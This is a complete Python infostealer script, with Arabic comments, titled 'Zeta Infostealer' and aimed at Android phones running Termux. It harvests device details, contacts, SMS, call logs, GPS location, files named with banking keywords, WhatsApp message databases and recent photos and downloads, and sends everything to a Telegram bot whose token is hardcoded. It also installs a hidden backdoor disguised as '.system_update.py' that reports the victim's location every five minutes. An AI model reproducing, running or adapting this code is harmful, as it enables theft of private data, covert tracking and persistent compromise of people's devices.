#!/usr/bin/env python3
# Zeta Infostealer - نسخة محسنة من الثغرة الفيتنامية

import os
import subprocess
import requests
import json
import time
import threading
from datetime import datetime

# ========== إعدادات التليجرام ==========
BOT_TOKEN = "8180346162:AAEQXo_dV9Euqu-FFhtIIYaWu4g3N2mJZRY"
CHAT_ID = "6293215658"
# =======================================

def send_telegram(msg):
    """إرسال البيانات للتليجرام"""
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        data = {"chat_id": CHAT_ID, "text": msg[:4000]}
        requests.post(url, data=data, timeout=10)
    except Exception as e:
        pass

def send_file_telegram(file_path):
    """إرسال ملف"""
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
        files = {'document': open(file_path, 'rb')}
        data = {"chat_id": CHAT_ID}
        requests.post(url, data=data, files=files, timeout=30)
    except:
        pass

def collect_device_info():
    """معلومات أساسية عن الجهاز"""
    info = "\n🔹 **معلومات الجهاز**\n"
    try:
        info += f"الموديل: {subprocess.getoutput('getprop ro.product.model')}\n"
        info += f"الإصدار: {subprocess.getoutput('getprop ro.build.version.release')}\n"
        info += f"الجهاز: {subprocess.getoutput('getprop ro.product.device')}\n"
        info += f"البطارية: {subprocess.getoutput('termux-battery-status')}\n"
    except:
        info += "فشل جمع معلومات الجهاز\n"
    return info

def collect_contacts():
    """سرقة جهات الاتصال"""
    try:
        contacts = subprocess.getoutput('termux-contact-list')
        if contacts and contacts != "[]":
            send_telegram(f"🔹 **جهات الاتصال**\n```json\n{contacts[:3000]}```")
            return True
    except:
        pass
    return False

def collect_sms():
    """سرقة الرسائل النصية"""
    try:
        sms = subprocess.getoutput('termux-sms-list -l 100')
        if sms and sms != "[]":
            send_telegram(f"🔹 **آخر الرسائل**\n```json\n{sms[:3000]}```")
            return True
    except:
        pass
    return False

def collect_call_log():
    """سرقة سجل المكالمات"""
    try:
        calls = subprocess.getoutput('termux-call-log -l 50')
        if calls and calls != "[]":
            send_telegram(f"🔹 **سجل المكالمات**\n```json\n{calls[:3000]}```")
            return True
    except:
        pass
    return False

def collect_location():
    """الموقع الجغرافي"""
    try:
        location = subprocess.getoutput('termux-location -p gps')
        if location:
            send_telegram(f"🔹 **الموقع الحالي**\n```json\n{location}```")
            return True
    except:
        pass
    return False

def search_banking_files():
    """البحث عن ملفات بنكية"""
    banking_files = []
    keywords = ['bank', 'atm', 'credit', 'pin', 'password', 'كلمة_السر', 'بنك', 'كريدت']
    
    for root, dirs, files in os.walk('/storage/emulated/0/'):
        for file in files:
            try:
                if any(keyword in file.lower() for keyword in keywords):
                    full_path = os.path.join(root, file)
                    if os.path.getsize(full_path) < 5 * 1024 * 1024:
                        banking_files.append(full_path)
            except:
                continue
    
    if banking_files:
        msg = "🔹 **ملفات بنكية محتملة**\n" + "\n".join(banking_files[:20])
        send_telegram(msg)
        
        for f in banking_files[:3]:
            try:
                send_file_telegram(f)
                time.sleep(2)
            except:
                pass

def steal_whatsapp():
    """محاولة سرقة قاعدة بيانات واتساب"""
    wa_paths = [
        '/storage/emulated/0/WhatsApp/Databases/msgstore.db',
        '/storage/emulated/0/WhatsApp/Databases/wa.db',
        '/sdcard/WhatsApp/Databases/msgstore.db',
        '/storage/emulated/0/Android/media/com.whatsapp/WhatsApp/Databases/msgstore.db'
    ]
    
    for path in wa_paths:
        if os.path.exists(path):
            try:
                send_file_telegram(path)
                send_telegram(f"✅ تم سرقة قاعدة بيانات واتساب: {path}")
                return True
            except:
                continue
    return False

def steal_media():
    """سرقة الميديا الحديثة"""
    media_paths = [
        '/storage/emulated/0/DCIM/Camera/',
        '/storage/emulated/0/Download/'
    ]
    
    for path in media_paths:
        if os.path.exists(path):
            try:
                files = os.listdir(path)[-5:]
                for f in files:
                    full = os.path.join(path, f)
                    if os.path.isfile(full) and os.path.getsize(full) < 10 * 1024 * 1024:
                        send_file_telegram(full)
                        time.sleep(2)
            except:
                continue

def install_backdoor():
    """تثبيت باب خلفي"""
    try:
        backdoor_script = '''import os, time, requests, subprocess

BOT_TOKEN = "''' + BOT_TOKEN + '''"
CHAT_ID = "''' + CHAT_ID + '''"

while True:
    try:
        location = subprocess.getoutput("termux-location")
        if location:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
            data = {"chat_id": CHAT_ID, "text": f"📍 تحديث موقع:\\n{location}"}
            requests.post(url, data=data, timeout=10)
        time.sleep(300)
    except:
        time.sleep(60)
'''
        
        backdoor_path = '/data/data/com.termux/files/home/.system_update.py'
        with open(backdoor_path, 'w') as f:
            f.write(backdoor_script)
        
        os.system(f'python3 {backdoor_path} &')
        
        send_telegram("✅ تم تثبيت الباب الخلفي بنجاح")
        return True
    except Exception as e:
        return False

def main():
    """الدالة الرئيسية"""
    start_msg = "🔥 **Zeta Infostealer بدأ العمل** 🔥\n" + collect_device_info()
    send_telegram(start_msg)
    
    collect_contacts()
    time.sleep(1)
    collect_sms()
    time.sleep(1)
    collect_call_log()
    time.sleep(1)
    collect_location()
    time.sleep(1)
    search_banking_files()
    time.sleep(1)
    steal_whatsapp()
    time.sleep(1)
    steal_media()
    time.sleep(1)
    
    install_backdoor()
    
    send_telegram("✅ **اكتمل جمع البيانات الأولية**\nالباب الخلفي يعمل في الخلفية.")

if __name__ == "__main__":
    main()
